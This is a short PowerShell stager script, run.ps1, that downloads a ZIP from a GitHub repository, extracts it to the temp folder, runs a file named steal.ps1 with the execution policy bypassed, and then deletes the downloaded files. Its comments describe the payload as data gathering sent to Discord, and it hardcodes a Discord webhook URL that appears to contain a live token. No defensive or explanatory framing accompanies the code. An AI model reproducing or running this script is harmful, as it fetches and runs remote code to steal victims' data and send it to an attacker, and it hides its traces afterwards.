# -------------------------------------------------------------
#  run.ps1
#  -------------------------------------------------------------
#  1. Download the repo ZIP
#  2. Extract it to a temp folder
#  3. Execute steal.ps1 (the data‑gathering & Discord‑sending logic)
#  4. Clean up temp files
# -------------------------------------------------------------

# ------------- CONFIGURATION -------------
$WebhookURL = "https://discord.com/api/webhooks/1582504927622860984/wGiY6Fvy7hTkDD30vlgc6oMb7ogio5ZFFW4vIYdDGuO_vhjGy7dSYAI-RciZ581h7oE8"   # <-- CHANGE THIS!
# ----------------------------------------

$TempDir   = "$env:TEMP\cautious-potato"
$ZipPath   = "$env:TEMP\cautious-potato.zip"

# 1️⃣ Download the latest ZIP from GitHub
Invoke-WebRequest `
    -Uri "https://github.com/kenjah090-boop/cautious-potato/archive/refs/heads/main.zip" `
    -OutFile $ZipPath `
    -UseBasicParsing

# 2️⃣ Extract it
if (Test-Path $TempDir) { Remove-Item $TempDir -Recurse -Force }
Expand-Archive -Path $ZipPath -DestinationPath $TempDir -Force

# 3️⃣ Execute the main script
$StealScript = Join-Path $TempDir "cautious-potato-main\steal.ps1"
powershell.exe -NoProfile -ExecutionPolicy Bypass -File $StealScript

# 4️⃣ Clean up
Remove-Item $ZipPath -Force -ErrorAction SilentlyContinue
Remove-Item $TempDir -Recurse -Force
